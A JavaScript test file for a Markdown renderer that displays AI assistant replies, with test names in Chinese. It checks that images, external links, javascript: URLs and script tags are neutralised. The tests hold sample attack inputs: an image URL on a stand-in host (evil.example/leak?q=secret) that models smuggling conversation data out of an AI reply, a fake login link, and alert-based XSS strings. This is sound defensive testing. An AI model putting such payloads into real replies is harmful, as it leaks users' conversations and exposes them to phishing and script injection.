import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import Markdown, { isInternalHref } from "./Markdown";

function render(markdown, props = null) {
  return renderToStaticMarkup(React.createElement(Markdown, props, markdown));
}

describe("AI 回覆的輸出防護", () => {
  it("不渲染圖片：外站圖片網址會被拿來偷帶對話內容", () => {
    const html = render("看這裡 ![x](https://evil.example/leak?q=secret)");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
  });

  it("外部連結只顯示文字與網址，不能點", () => {
    const html = render("[登入驗證](https://evil.example/login)");
    expect(html).not.toContain("<a");
    expect(html).toContain("登入驗證");
    expect(html).toContain("(https://evil.example/login)");
  });

  it("站內路徑照常可以點", () => {
    const html = render("到[我的資源](/my-resources)看看");
    expect(html).toContain('<a href="/my-resources">我的資源</a>');
  });

  it("javascript: 與原始 HTML 不會變成可執行的內容", () => {
    const html = render('[點我](javascript:alert(1)) <script>alert(1)</script>');
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("<script");
  });

  it("協定相對網址算外站", () => {
    expect(isInternalHref("//evil.example")).toBe(false);
    expect(isInternalHref("/jobs")).toBe(true);
    expect(isInternalHref("https://skylab.example/jobs")).toBe(false);
  });

  it("GFM 註腳的頁內連結不附原始錨點", () => {
    const html = render("內容[^1]\n\n[^1]: 出處");
    expect(html).not.toContain("(#");
    expect(html).toContain("出處");
  });

  it("自動連結的信箱與 www 網址不重複顯示", () => {
    const html = render("請寄信到 admin@school.edu.tw 詢問，或看 www.example.com");
    expect(html).not.toContain("(mailto:admin@school.edu.tw)");
    expect(html).not.toContain("(http://www.example.com)");
    expect(html).toContain("admin@school.edu.tw");
    expect(html).toContain("www.example.com");
  });

  it("含中文的網址不重複顯示百分比編碼版本", () => {
    const html = render("看 https://a.tw/說明");
    expect(html).not.toContain("%E8%AA%AA");
    expect(html).toContain("https://a.tw/說明");
  });
});

describe("共用 Markdown 的排版與 trusted", () => {
  it("清單照常輸出 ul／ol（符號由樣式補回）", () => {
    const html = render("- 甲\n- 乙\n\n1. 第一步\n2. 第二步");
    expect(html).toContain("<ul>");
    expect(html).toContain("<ol>");
    expect(html).toContain("<li>第二步</li>");
  });

  it("trusted（使用者自己的模型）：外部連結可點並開新分頁，圖片照常顯示", () => {
    const html = render("[文件](https://docs.example/a) ![圖](https://img.example/a.png)", { trusted: true });
    expect(html).toContain('<a href="https://docs.example/a" target="_blank" rel="noopener noreferrer">文件</a>');
    expect(html).toContain('<img src="https://img.example/a.png"');
  });

  it("trusted 也擋 javascript: 與原始 HTML", () => {
    const html = render('[點我](javascript:alert(1)) <script>alert(1)</script>', { trusted: true });
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("<script");
  });

  it("trusted 的註腳用同頁錨點且不開新分頁，目標 id 與錨點對得上", () => {
    const html = render("內容[^1]\n\n[^1]: 出處", { trusted: true });
    const targets = [...html.matchAll(/href="#([^"]+)"/g)].map((match) => match[1]);
    expect(targets.length).toBeGreaterThan(0);
    for (const target of targets) {
      expect(html).toContain(`id="${target}"`);
    }
    expect(html).not.toContain('target="_blank"');
    expect(html).not.toContain("user-content-user-content");
  });

  it("同一頁多則 trusted 回覆的註腳 id 不重複，錨點都有目標", () => {
    const markdown = "內容[^1]\n\n[^1]: 出處";
    const html = renderToStaticMarkup(
      React.createElement(
        React.Fragment,
        null,
        React.createElement(Markdown, { trusted: true }, markdown),
        React.createElement(Markdown, { trusted: true }, markdown),
      ),
    );
    const ids = [...html.matchAll(/id="([^"]+)"/g)].map((match) => match[1]);
    expect(ids.length).toBeGreaterThan(0);
    expect(new Set(ids).size).toBe(ids.length);
    for (const target of [...html.matchAll(/href="#([^"]+)"/g)].map((match) => match[1])) {
      expect(ids).toContain(target);
    }
    for (const describedby of [...html.matchAll(/aria-describedby="([^"]+)"/g)].map((match) => match[1])) {
      expect(ids).toContain(describedby);
    }
  });

  it("額外的元素渲染會套上，連結防護仍在", () => {
    const html = render("## 標題\n\n[外站](https://evil.example)", {
      components: { h2: ({ children }) => React.createElement("h2", { "data-custom": "yes" }, children) },
    });
    expect(html).toContain('<h2 data-custom="yes">標題</h2>');
    expect(html).not.toContain("<a");
  });
});
